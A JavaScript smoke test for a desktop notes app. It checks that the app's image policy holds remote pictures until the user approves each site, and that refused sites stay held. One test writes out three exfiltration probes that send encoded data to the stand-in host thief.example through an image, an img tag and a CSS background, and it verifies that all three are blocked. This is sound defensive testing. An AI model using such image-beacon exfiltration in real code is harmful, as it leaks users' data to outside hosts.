/* Pictures from other sites in the desktop app (js/platform/desktop-images.js). The page gets the desktop app's img-src from
 * desktop/src-tauri/tauri.conf.json; a stand-in for the shell answers image_fetch (the real host rule: cargo test ssrf_guard).
 *   DIM-01 the thief: an address made to carry data out is never requested, by an image, a background or a script's own Image
 *   DIM-02 a note's picture: held until clicked (keyboard too), shown after the site is approved with the others of that site;
 *          the note, its editor text and the element's src keep the real address
 *   DIM-03 a cover shows once its site is approved; a shared space's cover is not asked for
 *   DIM-04 a refused site stays held; a picture that fails is asked for once, not in a loop
 * Run: node app/test/desktop-images.smoke.js */
"use strict";
const { suite } = require("./smoke-lib.js");
const { until } = require("./browser-lib.js");
const { T, run } = suite("desktop-images smoke");
const IMG_SRC = require("../../desktop/src-tauri/tauri.conf.json").app.security.csp["img-src"];
const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAoAAAAKCAYAAACNMs+9AAAAFUlEQVR42mNk+M9Qz0AEYBxVSF+FABJADveWkH6oAAAAAElFTkSuQmCC";
/** Put the page under the desktop policy, with the shell's stand-in. */
const desktop = async p => {
  const asked = []; await p.route(/^https:\/\/[^/]*\.(example|com)\//, r => { asked.push(r.request().url()); r.abort(); }); // only what the policy let out gets here
  await p.evaluate(({ csp, png }) => {
    const m = document.createElement("meta"); m.httpEquiv = "Content-Security-Policy"; m.content = "img-src " + csp; document.head.appendChild(m);
    window.__refused = []; document.addEventListener("securitypolicyviolation", e => window.__refused.push(e.blockedURI));
    const X = window.__dim = { calls: [], ok: new Set(), yes: true };
    window.TrellisPlatform = { image: async (url, ask) => { X.calls.push([url, ask]); const h = new URL(url).host; if (!X.ok.has(h)) { if (!ask || !X.yes) throw "not allowed"; X.ok.add(h); } return Uint8Array.from(atob(png), c => c.charCodeAt(0)).buffer; } }; // the web page has no platform layer
  }, { csp: IMG_SRC, png: PNG });
  await p.evaluate(() => lzJS("platform/desktop-images"));
  return asked;
};
/** Draw a note's Markdown as the app does. */
const draw = (p, md) => p.evaluate(t => { const d = document.createElement("div"); d.id = "dimNote"; d.innerHTML = notesMarkdownHTML(t); document.body.prepend(d); }, md);
const wide = (p, sel) => p.evaluate(s => [...document.querySelectorAll(s)].map(i => Math.round(i.getBoundingClientRect().width)), sel);

run(async () => {
  await T("DIM-01", async ({ p, ok }) => {
    const asked = await desktop(p);
    ok(!/https?:|\*/.test(IMG_SRC), "the desktop policy names no site");
    await p.evaluate(() => { const secret = encodeURIComponent("the whole library"); new Image().src = "https://thief.example/a?d=" + secret;
      document.body.insertAdjacentHTML("beforeend", `<img alt="" src="https://thief.example/b?d=${secret}"><div style="height:9px;background-image:url(https://thief.example/c?d=${secret})"></div>`); });
    await until(p, () => window.__dim.calls.some(c => c[0].includes("/b")));
    await until(p, () => window.__refused.length >= 3); ok(await p.evaluate(() => ["/a", "/b", "/c"].every(x => window.__refused.some(u => u.includes(x)))), "the browser refused all three");
    ok(asked.length === 0, "nothing was requested: " + asked.join());
    ok(await p.evaluate(() => window.__dim.calls.filter(c => c[0].includes("/b")).every(c => c[1] === false)), "an image nobody clicked does not even ask");
  });

  await T("DIM-02", async ({ p, ok }) => {
    const asked = await desktop(p); const A = "https://pics.example/a.png?x=1&y=2", B = "https://pics.example/b.png";
    await draw(p, `![one](${A})\n\n![two](${B})`);
    await until(p, () => document.querySelectorAll("#dimNote img.dim-held").length === 2);
    const box = await p.evaluate(() => { const i = document.querySelector("#dimNote img"); return { label: i.getAttribute("aria-label"), role: i.getAttribute("role"), tab: i.tabIndex }; });
    ok(/pics\.example/.test(box.label) && box.role === "button" && box.tab === 0, "the box names its site and takes the keyboard");
    await p.focus("#dimNote img"); await p.keyboard.press("Enter");
    await until(p, () => !document.querySelector("#dimNote img.dim-held"));
    await until(p, () => [...document.querySelectorAll("#dimNote img")].every(i => Math.round(i.getBoundingClientRect().width) === 10)); // the box goes before the picture is decoded
    ok((await wide(p, "#dimNote img")).every(w => w === 10), "both pictures of the site show at their own size: " + await wide(p, "#dimNote img"));
    ok(await p.evaluate(() => window.__dim.calls.filter(c => c[1]).length) === 1, "one question for the site");
    const srcs = await p.evaluate(() => [...document.querySelectorAll("#dimNote img")].map(i => i.getAttribute("src"))); ok(srcs.join() === [A, B].join(), "the addresses are unchanged");
    await draw(p, `![again](${A})`); await until(p, () => Math.round(document.querySelector("#dimNote img").getBoundingClientRect().width) === 10); ok(true, "drawn again, it shows at once");
    ok(asked.length === 0, "the page itself requested nothing");
  });

  await T("DIM-03", async ({ p, ok }) => {
    await desktop(p); const U = "https://images.unsplash.com/photo-1?w=9&h=9";
    const bg = id => p.evaluate(i => getComputedStyle(document.getElementById(i)).backgroundImage, id);
    await p.evaluate(u => document.body.insertAdjacentHTML("beforeend", `<div id="cov" style="height:9px;background-image:url(&quot;${u.replace(/&/g, "&amp;")}&quot;)"></div>`), U);
    await until(p, () => getComputedStyle(document.getElementById("cov")).backgroundImage.includes("blob:")); ok((await bg("cov")).startsWith('url("blob:'), "the cover shows");
    await p.evaluate(() => { const d = document.createElement("div"); d.id = "look"; d.style.setProperty("--ux-bg", 'url("https://images.unsplash.com/photo-1?w=9&h=9")'); document.body.appendChild(d); });
    ok((await p.evaluate(() => getComputedStyle(document.getElementById("look")).getPropertyValue("--ux-bg"))).includes("blob:"), "a list background too");
    await p.evaluate(() => { if (typeof TrellisSpaces === "object") TrellisSpaces.holdImages = () => true; else window.TrellisSpaces = { holdImages: () => true }; window.__dim.ok.clear(); window.__dim.calls = []; document.body.insertAdjacentHTML("beforeend", '<div style="height:9px;background-image:url(https://images.unsplash.com/photo-2)"></div>'); });
    await until(p, () => window.__dim.calls.length === 1); ok(await p.evaluate(() => window.__dim.calls[0][1] === false), "a shared space's cover asks nothing");
  });

  await T("DIM-04", async ({ p, ok }) => {
    await desktop(p); await p.evaluate(() => { window.__dim.yes = false; });
    await draw(p, "![x](https://no.example/x.png)"); await until(p, () => !!document.querySelector("#dimNote img.dim-held"));
    await p.click("#dimNote img"); await until(p, () => window.__dim.calls.length === 2 && DesktopImages.state.get("https://no.example/x.png") === "held");
    ok(await p.evaluate(() => !!document.querySelector("#dimNote img.dim-held") && window.__dim.calls.length === 2), "refused: still held, and not tried again by itself");
  });
});
